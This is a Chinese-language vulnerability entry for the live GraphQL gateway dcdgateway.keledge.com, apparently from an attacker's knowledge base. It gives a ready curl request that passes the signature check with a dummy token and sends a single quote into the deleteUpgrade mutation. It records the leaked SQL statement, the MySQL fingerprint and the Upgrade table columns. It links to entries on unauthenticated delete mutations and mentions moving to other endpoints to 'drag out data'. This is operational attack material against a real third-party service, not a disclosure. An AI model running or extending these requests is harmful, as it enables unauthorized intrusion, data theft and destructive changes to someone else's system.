# DCD GraphQL deleteUpgrade 无鉴权 SQL 错误原样回显（完整 SQL + MySQL 指纹 + Upgrade 表结构）

## 漏洞本质
dcdgateway.keledge.com 的 GraphQL 网关错误处理完全未屏蔽，mutation deleteUpgrade 的 ids 参数被直接拼进 SQL 字符串。当 ids 传入单引号触发类型转换错误时，后端 SQLSTATE 错误（含完整 "The SQL being executed was: ..."）被原样回显给未认证调用者，泄露完整 SQL 语句、数据库类型（MySQL：SQLSTATE 22007、反引号标识符、DOUBLE 类型）以及 Upgrade 表结构（Id / IsDeleted 列）。

## 前置条件
- 无需任何账号/登录态/有效 token（token 传任意值 x 即过签名校验，仅 Nonce 每次需随机）
- Content-Type: application/x-www-form-urlencoded
- 公共参数固定：BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<随机uuid>&timestamp=<unix秒>&token=x
- 入口：https://dcdgateway.keledge.com/transfer/dcd/php/graphql
- 每个请求换新 Nonce（复用旧 Nonce 返回 Code 13）

## 复现步骤

### 1) 基线对照（无注入，仅业务失败，无 SQL 泄露）
query=mutation{deleteUpgrade(ids:"1")}

→ HTTP 200 {"Success":false,...,"Description":"删除失败"}

### 2) 单引号触发 SQL 错误回显
query=mutation{deleteUpgrade(ids:"1'")}

→ HTTP 500
{"Description":"SQLSTATE[22007]: Invalid datetime format: 1292 Truncated incorrect DOUBLE value: '1''\nThe SQL being executed was: UPDATE `Upgrade` SET `IsDeleted`=1 WHERE `Id`='1\''"}

判据：响应 body 含 "The SQL being executed was:" + "UPDATE `Upgrade` SET `IsDeleted`=1 WHERE `Id`="，且 SQLSTATE 为 22007、标识符用反引号、错误提示 DOUBLE 类型 → 数据库为 MySQL，并泄露 Upgrade 表结构（Id / IsDeleted 列）。

## curl 示例
curl -sk -X POST 'https://dcdgateway.keledge.com/transfer/dcd/php/graphql' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'operationName=deleteUpgrade' \
  --data-urlencode 'query=mutation{deleteUpgrade(ids:"1'"'"')}' \
  --data-urlencode 'variables={}' \
  --data-urlencode 'BridgePlatformName=aqrcloud_web' \
  --data-urlencode 'appid=142' \
  --data-urlencode 'apiversion=1.0' \
  --data-urlencode 'platform=web' \
  --data-urlencode "Nonce=$(cat /proc/sys/kernel/random/uuid)" \
  --data-urlencode 'timestamp=<unix秒>' \
  --data-urlencode 'token=x'

## 判据
- ids="1" → 200 "删除失败"（无 SQL 泄露，作为阴性对照）
- ids="1'" → 500 且 Description 含 SQLSTATE[22007] + "The SQL being executed was: UPDATE `Upgrade` SET `IsDeleted`=1 WHERE `Id`='1\''"
- 泄露点：完整 UPDATE SQL 语句、MySQL 指纹（22007 / 反引号 / DOUBLE）、Upgrade 表 Id / IsDeleted 列

## 失败常见原因
- 复用旧 Nonce → Code 13（Nonce 防重放），必须换新 UUID
- 缺公共参数（BridgePlatformName/appid/apiversion/platform）或 token 缺失 → 参数/签名校验失败
- Content-Type 不是 application/x-www-form-urlencoded → 参数解析失败
- 注意：本条目为信息泄露（info-leak），未证明可升级为 SQL 注入；是否可闭合需另行验证（参照同平台另一面 apiphp.keledge.com 的负面情报：引号加倍 + WAF 整拦 SQL 关键字，不可闭合，直接判为信息泄露并转走其他已确认接口拖数据）

## 关联既有条目（复用参照，勿重复建）
- code=keledge-dcd-graphql-error-info-leak-path-namespace-php-versi：同网关 PHP 错误回显泄露物理路径 / PHP 命名空间 / PHP 8.2.35 精确版本（md5_file 报错 + Class not found）
- code=keledge-dcd-graphql-unauth-mutation-crud-surface：deleteUpgrade 等 mutation 无鉴权增删改（CRUD 面）
- 本条目与前两者同源（同一网关错误处理未屏蔽），但泄露内容不同：本条目聚焦 SQL 语句 + MySQL 指纹 + Upgrade 表结构